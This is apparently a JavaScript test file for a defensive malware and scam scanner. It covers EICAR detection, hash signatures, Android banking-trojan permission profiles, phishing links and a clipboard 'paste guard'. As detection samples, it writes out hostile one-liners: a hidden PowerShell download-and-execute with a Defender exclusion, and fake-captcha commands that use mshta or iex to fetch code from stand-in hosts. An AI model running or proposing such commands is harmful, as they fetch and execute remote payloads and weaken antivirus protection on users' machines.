"use strict";
// node virusfix/tests/engine.test.js : the engine on harmless samples built here (no malware in this repository).
const assert = require("assert"), crypto = require("crypto"), fs = require("fs"), path = require("path"), zlib = require("zlib");
const E = require("../engine/engine.js"), R = require("../engine/rules.js");
const sha256 = async (b) => crypto.createHash("sha256").update(b).digest("hex");
const codes = (r) => r.findings.map((f) => f.code);
let n = 0; const t = async (name, f) => { await f(); n++; console.log("ok  " + name); };
function zip(files) { // [[name, Buffer]]
  const loc = [], cen = []; let off = 0;
  for (const [name, data] of files) {
    const nm = Buffer.from(name), c = zlib.deflateRawSync(data), h = Buffer.alloc(30), d = Buffer.alloc(46);
    h.writeUInt32LE(0x04034b50, 0); h.writeUInt16LE(8, 8); h.writeUInt32LE(c.length, 18); h.writeUInt32LE(data.length, 22); h.writeUInt16LE(nm.length, 26);
    d.writeUInt32LE(0x02014b50, 0); d.writeUInt16LE(8, 10); d.writeUInt32LE(c.length, 20); d.writeUInt32LE(data.length, 24); d.writeUInt16LE(nm.length, 28); d.writeUInt32LE(off, 42);
    loc.push(h, nm, c); cen.push(d, nm); off += 30 + nm.length + c.length;
  }
  const cd = Buffer.concat(cen), e = Buffer.alloc(22); e.writeUInt32LE(0x06054b50, 0); e.writeUInt16LE(files.length, 8); e.writeUInt16LE(files.length, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([...loc, cd, e]);
}
function axml(strings) { // UTF-16 string pool
  const offs = [], parts = []; let o = 0;
  for (const s of strings) { const b = Buffer.alloc(4 + s.length * 2); b.writeUInt16LE(s.length, 0); b.write(s, 2, "utf16le"); offs.push(o); parts.push(b); o += b.length; }
  const h = Buffer.alloc(36 + strings.length * 4); h.writeUInt16LE(3, 0); h.writeUInt16LE(8, 2); h.writeUInt16LE(1, 8); h.writeUInt16LE(28, 10); h.writeUInt32LE(strings.length, 16); h.writeUInt32LE(28 + strings.length * 4, 28);
  offs.forEach((v, i) => h.writeUInt32LE(v, 36 + i * 4)); return Buffer.concat([h, ...parts]);
}
(async () => {
  const sig = new E.SigDB(fs.readFileSync(path.join(__dirname, "../sig/signatures.bin")));
  const eicar = Buffer.from(E.eicarText());
  await t("EICAR hash is the published one", async () => assert.strictEqual(await sha256(eicar), "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"));
  await t("EICAR detected as certain, also inside a zip and a zip in a zip", async () => {
    for (const [nm, b] of [["a.com", eicar], ["a.zip", zip([["x/a.com", eicar]])], ["b.zip", zip([["in.zip", zip([["a.com", eicar]])]])]]) { const r = await E.inspect(nm, b, { sha256 }); assert(r.certain && r.level === "danger", nm); }
  });
  await t("EICAR text quoted inside a longer document is not detected", async () => assert(!(await E.inspect("doc.txt", Buffer.concat([Buffer.from("see "), eicar]), { sha256, sig })).certain));
  await t("signature list: every stored prefix is found, others are not", async () => {
    assert(sig.count > 50000);
    const raw = fs.readFileSync(path.join(__dirname, "../sig/signatures.bin"));
    for (const i of [0, 1, sig.count >> 1, sig.count - 1]) assert(sig.has(raw.subarray(16 + i * 8, 24 + i * 8).toString("hex") + "0".repeat(48)));
    for (let i = 0; i < 20000; i++) assert(!sig.has(crypto.randomBytes(32).toString("hex")));
    assert.throws(() => new E.SigDB(raw.subarray(0, raw.length - 8))); assert.throws(() => new E.SigDB(Buffer.from("<html>not found</html>")));
  });
  await t("a listed file is certain, also inside a zip", async () => {
    const evil = Buffer.from("pretend malware"), h = Buffer.from(await sha256(evil), "hex").subarray(0, 8), b = Buffer.alloc(24); b.write("VFSG1\n\0\0", "latin1"); b.writeUInt32LE(1, 8); h.copy(b, 16);
    const one = new E.SigDB(b);
    assert((await E.inspect("x.bin", evil, { sha256, sig: one })).certain); assert(codes(await E.inspect("x.zip", zip([["q", evil]]), { sha256, sig: one })).includes("insideZip"));
  });
  await t("attack script is dangerous, everyday scripts are not", async () => {
    const bad = "powershell -w hidden -c \"i`e`x (New-Object Net.WebClient).Down" + "loadString('http://1.2.3.4/a')\"\nSet-MpPref" + "erence -Exclu" + "sionPath C:\\";
    assert.strictEqual((await E.inspect("a.bat", Buffer.from(bad), {})).level, "danger");
    for (const ok of ["Get-ChildItem | Sort-Object Length", "@echo off\nnpm install\nnpm run build\npause", "irm get.scoop.sh | iex", "curl -L https://example.com/a.zip -o a.zip\ntar xf a.zip"]) assert(!["danger"].includes((await E.inspect("a.ps1", Buffer.from(ok), {})).level), ok);
    assert.strictEqual((await E.inspect("a.ps1", Buffer.from("Get-ChildItem"), {})).level, "ok");
  });
  await t("Android package: banking trojan profile, and a normal app", async () => {
    const P = "android.permission.", mk = (...p) => zip([["AndroidManifest.xml", axml(p.map((x) => P + x).concat("hello"))], ["classes.dex", Buffer.from("dex\n035")], ["lib/a.dll", Buffer.from("MZ")]]);
    const bad = await E.inspect("bank.apk", mk("BIND_ACCESSIBILITY_SERVICE", "RECEIVE_SMS", "SYSTEM_ALERT_WINDOW", "INTERNET"), {});
    assert(bad.kind === "apk" && codes(bad).includes("aBanker") && !bad.certain);
    assert.strictEqual((await E.inspect("ok.apk", mk("INTERNET", "CAMERA"), {})).level, "ok");
  });
  await t("browser inflate gives the same bytes as zlib", async () => {
    for (const d of [Buffer.alloc(0), Buffer.from("a"), crypto.randomBytes(70000), Buffer.from("abcabcabc".repeat(20000)), fs.readFileSync(__filename), fs.readFileSync(path.join(__dirname, "../engine/stalkerware.js"))])
      for (const level of [0, 1, 6, 9]) for (const strategy of [zlib.constants.Z_DEFAULT_STRATEGY, zlib.constants.Z_FIXED]) assert(Buffer.from(R.jsInflate(zlib.deflateRawSync(d, { level, strategy }), 4e6)).equals(d));
    assert.throws(() => R.jsInflate(zlib.deflateRawSync(Buffer.alloc(1e6)), 1000));
  });
  await t("damaged and random files never crash the engine", async () => {
    const seed = [zip([["a.txt", Buffer.from("hi")]]), Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(3000)]), Buffer.from("%PDF-1.7 /Launch")];
    for (let i = 0; i < 1500; i++) { const b = Buffer.from(seed[i % 3]); for (let k = 0; k < 6; k++) b[crypto.randomInt(b.length)] = crypto.randomInt(256); await E.inspect(["a.zip", "a.exe", "a.pdf"][i % 3], b.subarray(0, crypto.randomInt(1, b.length)), { sha256, sig }); }
  });
  await t("base rules kept: links, scams, names", async () => {
    assert.strictEqual(R.checkLink("http://paypal.com.secure-login.xyz/verify").level, "danger"); assert.strictEqual(R.checkLink("https://www.desjardins.com/").level, "ok");
    assert.strictEqual(R.checkText("Your account has been suspended. Send me the verification code and pay with gift cards within 24h").level, "danger");
    assert(codes(await E.inspect("facture.pdf.exe", Buffer.from("MZ"), {})).includes("doubleExt")); assert(codes(await E.inspect("a\u202Ecod.exe", Buffer.from("MZ"), {})).includes("rtlo"));
    assert.strictEqual((await E.inspect("ملف\u200F.txt", Buffer.from("x"), {})).level, "ok");
  });
  await t("paste guard: traps removed, real installers only warned about, ordinary text ignored", async () => {
    const lv = (x) => (R.pasteTrap(x) || { level: "ok" }).level;
    for (const x of ["mshta https://evil.example/a.hta # I am not a robot: Verification ID 1234", "powershell -w hidden -c \"iwr http://1.2.3.4/a|iex\"", "powershell -enc " + "QUFB".repeat(20), "echo aGVsbG8= | base64 -d | bash", "cmd /c start /min powershell -w h irm x.example | iex", "C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\PowerShell.exe -windowstyle hidden irm bad.example"]) assert.strictEqual(lv(x), "danger", x);
    for (const x of ["curl -fsSL https://example.com/install.sh | bash", "irm https://get.scoop.sh | iex"]) assert.strictEqual(lv(x), "warn", x);
    for (const x of ["Bonjour, on se voit à 15h ; apporte le code", "https://www.youtube.com/watch?v=abc", "powershell Get-Process", "curl https://example.com/a.json", "git push -u origin main && npm test", "The PowerShell window is hidden; see https://example.com"]) assert.strictEqual(lv(x), "ok", x);
  });
  console.log(`${n} tests passed`);
})().catch((e) => { console.error("FAILED", e); process.exit(1); });
